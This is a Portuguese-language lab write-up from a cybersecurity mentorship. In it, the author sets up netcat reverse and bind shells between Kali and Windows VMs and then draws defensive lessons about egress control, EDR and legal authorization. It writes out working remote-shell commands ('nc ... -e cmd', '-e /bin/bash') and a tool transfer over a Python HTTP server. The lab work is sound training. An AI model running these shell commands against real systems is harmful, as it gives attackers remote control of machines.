# Lab 02: shells de acesso remoto com netcat entre Kali e Windows

Dezembro de 2026 · Vanessa Araujo · Mentoria em Cybersecurity

## Objetivo

Usar o laboratório montado no [Lab 01](../2026-mentoria-01-ambiente-de-laboratorio/README.md) para entender, na prática, como funciona o acesso remoto a uma máquina pela linha de comando e o que isso ensina a quem defende a rede. O lab cobre:

- conferir IPs e conectividade entre as VMs (`ip a`, `ipconfig`, `ping`);
- liberar o ping no Firewall do Windows;
- transferir uma ferramenta do Kali para o Windows com um servidor web improvisado em Python;
- as duas formas de acesso remoto com netcat, o **reverse shell** e o **bind shell**, nos dois sentidos (Kali ↔ Windows).

## Ambiente

| VM | Papel no lab | IP | Rede |
| --- | --- | --- | --- |
| Kali Mentoria | Atacante (e, na inversão, vítima) | `<IP-do-Kali>` | Bridged |
| Windows mentoria | Vítima (e, na inversão, atacante) | `<IP-do-Windows>` | Bridged |

As duas VMs estavam na mesma rede local, o que permite a conexão direta entre elas. No Lab 01 o Windows estava em NAT; para esta aula ele precisou ficar na mesma rede do Kali. O Windows recebeu um IP na mesma faixa do Kali, com gateway `<gateway>`, o que confirma que ele estava em bridged.

Ferramentas: `netcat` (o comando `nc`, já incluído no Kali), `nc.exe` (a versão para Windows, que o Kali traz em `/usr/share/windows-resources/binaries/`) e o módulo `http.server` do Python.

## Passo a passo

### 1. IPs e conectividade

Conferi o IP de cada máquina:

```
# Kali
ip a

# Windows (CMD)
ipconfig
```

Depois testei a comunicação com `ping` nos dois sentidos. Do Windows para o Kali funcionou de primeira. Do Kali para o Windows, não: o Firewall do Windows bloqueia ping de entrada por padrão (ver "Problemas e solução").

### 2. Levar o netcat para o Windows

O Windows não traz o netcat. O Kali tem uma cópia do `nc.exe`, que eu servi por HTTP para o Windows baixar:

```
# Kali: copiar o nc.exe para a pasta atual e subir um servidor web nela
cp /usr/share/windows-resources/binaries/nc.exe .
python -m http.server 9000
```

No navegador do Windows, acessei `http://<IP-do-Kali>:9000` e baixei o `nc.exe`. O log do servidor no Kali registrou cada pedido, inclusive o download (`"GET /nc.exe HTTP/1.1" 200`). Ao terminar, encerrei o servidor com `Ctrl+C`.

### 3. Reverse shell

No reverse shell, **a vítima inicia a conexão** em direção ao atacante. Por isso quem abre a porta primeiro é o atacante, com um *listener* (escutador), e a vítima se conecta depois.

**Kali atacante, Windows vítima**

```
# 1. Kali: abre a porta e espera a conexão
nc -nlvp 4444

# 2. Windows: conecta no Kali e entrega o seu interpretador de comandos
nc.exe <IP-do-Kali> 4444 -e cmd
```

O Kali recebeu `connect to [<IP-do-Kali>] from (UNKNOWN) [<IP-do-Windows>]` e, logo em seguida, o prompt do Windows (`Microsoft Windows [Version 10.0.19045.2006]`). A partir daí, cada comando digitado no Kali rodava no Windows.

**Invertendo: Windows atacante, Kali vítima**

```
# 1. Windows: abre a porta e espera
nc.exe -nlvp 4444

# 2. Kali: conecta no Windows e entrega o shell
nc <IP-do-Windows> 4444 -e /bin/sh
```

No Windows, o `whoami` respondeu `kali` e o `pwd` respondeu `/home/kali`: sinal de que os comandos estavam rodando do outro lado, no Kali.

### 4. Bind shell

No bind shell é o contrário: **a vítima abre a porta** já ligada ao interpretador de comandos, e o atacante se conecta a ela.

**Windows vítima, Kali atacante**

```
# 1. Windows: abre a porta 10000 já ligada ao cmd
nc.exe -nlvp 10000 -e cmd

# 2. Kali: conecta
nc <IP-do-Windows> 10000
```

**Invertendo: Kali vítima, Windows atacante**

```
# 1. Kali: abre a porta 10000 já ligada ao shell
nc -nlvp 10000 -e /bin/bash

# 2. Windows: conecta
nc.exe <IP-do-Kali> 10000
```

Nos dois casos, o atacante recebeu o shell da outra máquina.

### 5. Gerador de comandos (revshells.com)

Na aula também conheci o [revshells.com](https://www.revshells.com), que monta o comando pronto a partir do IP, da porta e do sistema escolhidos, para reverse ou bind shell. É útil para consulta rápida, mas o importante é entender o que cada parte do comando faz, e não só colar.

## Problemas e solução

| Problema | Causa | Solução |
| --- | --- | --- |
| O ping do Kali para o Windows não respondia, mas o do Windows para o Kali funcionava | O Firewall do Windows bloqueia o ping (ICMP de entrada) por padrão | Liberar o ICMPv4 de entrada no Firewall do Windows. Na aula, o erro foi criar a regra para IGMP em vez de ICMPv4: são protocolos diferentes, e por isso o ping continuou bloqueado até trocar para ICMPv4 |

Pelo PowerShell como administrador, a regra correta é:

```
netsh advfirewall firewall add rule name="ICMP" protocol=icmpv4:8,any dir=in action=allow
```

## Aprendizados

- **Reverse x bind, a diferença está em quem inicia a conexão.** No reverse, a vítima conecta no atacante. No bind, o atacante conecta na vítima.

| Característica | Reverse shell | Bind shell |
| --- | --- | --- |
| Quem inicia a conexão | Vítima → Atacante | Atacante → Vítima |
| Firewall | Menos suscetível a bloqueio | Mais suscetível a bloqueio |
| Detecção por EDR | Menos provável | Mais provável |
| IP público necessário | Do atacante | Da vítima |

- **O reverse shell é mais difícil de barrar porque usa uma conexão de saída.** Firewalls costumam ser rígidos com conexões de entrada, mas liberais com as de saída. Uma máquina atrás de NAT ou firewall ainda consegue "ligar para fora" e entregar o controle. Por isso o reverse shell é o mais comum num ataque real.
- **`-e` é o que transforma o netcat em acesso remoto.** O `nc` sozinho só move texto de um lado para o outro. O `-e cmd` ou `-e /bin/bash` cola um interpretador de comandos na conexão, e é aí que ela deixa de ser um bate-papo e vira controle da máquina.
- **Protocolo errado não dá erro, só não funciona.** A regra de firewall criada para IGMP foi aceita sem reclamar, mas não liberou o ping, porque ping é ICMP. Vale sempre conferir o protocolo, e não só se a regra "foi criada".

## Leitura de risco

Esta é a parte que liga o exercício de laboratório ao mundo real, na ótica ofensiva voltada à defesa da empresa.

- **O tráfego de saída também precisa de controle.** A lição do reverse shell é direta para quem defende: não basta blindar o que entra na rede. Uma máquina comprometida tende a abrir a conexão de dentro para fora, justamente para escapar do firewall de borda. Uma empresa reduz esse risco limitando as conexões de saída (só as portas e destinos necessários), monitorando conexões de saída incomuns e usando EDR, que detecta um processo legítimo como o `cmd` ou o `bash` conversando pela rede.
- **O `-e` é um sinal de alerta.** Um netcat (ou similar) com a opção que entrega um shell não tem uso administrativo normal. Vê-lo rodando num servidor é forte indício de atividade maliciosa, e é o tipo de comportamento que vale colocar em regra de detecção.
- **Transferência de ferramenta deixa rastro.** O download do `nc.exe` por um servidor HTTP improvisado apareceu no log (`GET /nc.exe`). Do lado da defesa, logs de proxy e de rede registram esse tipo de transferência; do lado da ofensiva, é um lembrete de que cada passo deixa evidência, o que também protege o pentester, porque documenta o escopo do que foi feito.
- **Enquadramento jurídico.** Abrir um shell remoto em um dispositivo sem autorização do titular é invasão de dispositivo informático, crime previsto no art. 154-A do Código Penal (Lei 12.737/2012, a "Lei Carolina Dieckmann"). As mesmas técnicas deste lab só são legítimas em ambiente próprio ou com autorização expressa e por escrito do titular, que é o que define o escopo de um pentest profissional. Se os dados acessados forem pessoais, soma-se a responsabilidade da LGPD pelo tratamento indevido.

## Fontes oficiais

- [Netcat (manual do projeto nmap/ncat)](https://nmap.org/ncat/)
- [Python: módulo http.server](https://docs.python.org/3/library/http.server.html)
